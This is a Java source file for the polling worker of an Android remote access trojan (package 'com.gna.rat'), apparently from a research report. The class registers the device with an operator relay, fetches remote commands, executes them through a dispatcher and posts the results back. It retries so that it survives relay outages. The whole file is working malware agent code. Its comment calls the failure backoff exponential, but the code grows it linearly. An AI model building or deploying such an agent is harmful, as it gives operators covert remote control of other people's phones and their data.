package com.gna.rat;

import android.content.Context;
import android.util.Log;

import org.json.JSONObject;

/**
 * The polling worker (report Section 4.7, Algorithm 4.2).
 *
 * On first run: register with the relay, then schedule the polling loop.
 * On each tick: open an outbound request, read the response, and if it
 * contains a command, dispatch it and send the result back over the same
 * channel. If it is empty, sleep for the interval.
 *
 * On a connection failure: back off exponentially up to a cap, then retry.
 * A relay outage therefore costs the payload nothing but idle time, which
 * is what makes the design robust to relay restarts.
 */
public final class PollWorker implements Runnable {

    private static final String TAG = "RATAgent";

    /** Cap on the connection-failure backoff, in seconds. */
    private static final int FAILURE_BACKOFF_CAP = 300;

    private final Context ctx;
    private volatile boolean running = true;
    private volatile RelayTransport transport;

    /** Consecutive failures, used for the exponential backoff. */
    private int failures = 0;

    public PollWorker(Context ctx) {
        this.ctx = ctx.getApplicationContext();
    }

    public void quit() {
        running = false;
    }

    @Override
    public void run() {
        String deviceId = Config.deviceId(ctx);
        String token = Config.operatorToken(ctx);

        RelayTransport t = new RelayTransport(Config.relayUrl(ctx));
        transport = t;

        // Register once at startup. A failure here is not fatal: the loop
        // below retries the registration on its next tick.
        try {
            t.register(deviceId, token);
            Config.setRegistered(ctx, true);
            Log.i(TAG, "registered with relay, device_id=" + deviceId);
        } catch (Throwable e) {
            Log.w(TAG, "initial registration failed: " + e.getMessage());
        }

        int interval = Config.pollMin(ctx);
        int idlePolls = 0;

        while (running) {
            try {
                RelayTransport.Command command = t.poll(deviceId, token);

                if (command == null) {
                    // Nothing waiting. Adaptive interval (Algorithm 4.3):
                    // lengthen the gap while idle, reset the moment a
                    // command arrives.
                    idlePolls++;
                    if (idlePolls >= 4) {
                        int max = Config.pollMax(ctx);
                        if (interval < max) {
                            interval = Math.min(interval * 2, max);
                            Log.i(TAG, "idle, backing off to " + interval + "s");
                        }
                    }
                    failures = 0;
                } else {
                    idlePolls = 0;
                    interval = Config.pollMin(ctx);
                    Log.i(TAG, "cmd " + command.cmdId + ": " + command.cmdType
                            + " " + command.cmdArg);

                    String status = "ok";
                    String payload;
                    try {
                        JSONObject result = Dispatcher.execute(ctx,
                                command.cmdType, command.cmdArg);
                        payload = result.toString();
                        if (result.has("error")) {
                            status = "error";
                        }
                    } catch (Throwable e) {
                        status = "error";
                        JSONObject o = new JSONObject();
                        try {
                            o.put("error", String.valueOf(e.getMessage()));
                        } catch (Throwable ignored) {
                        }
                        payload = o.toString();
                    }

                    try {
                        t.postResult(deviceId, token, command.cmdId, status, payload);
                        Log.i(TAG, "cmd " + command.cmdId + ": result posted");
                    } catch (Throwable e) {
                        Log.w(TAG, "cmd " + command.cmdId
                                + ": failed to post result: " + e.getMessage());
                    }
                }
            } catch (Throwable e) {
                // Connection failure: exponential backoff up to the cap.
                failures++;
                int backoff = Math.min(failures * 5, FAILURE_BACKOFF_CAP);
                Log.w(TAG, "poll failed (" + failures + "): "
                        + e.getMessage() + ", retry in " + backoff + "s");
                sleepSeconds(backoff);
                continue;
            }

            sleepSeconds(interval);
        }
    }

    private void sleepSeconds(int seconds) {
        long deadline = System.currentTimeMillis() + seconds * 1000L;
        while (running && System.currentTimeMillis() < deadline) {
            try {
                Thread.sleep(500);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                return;
            }
        }
    }
}
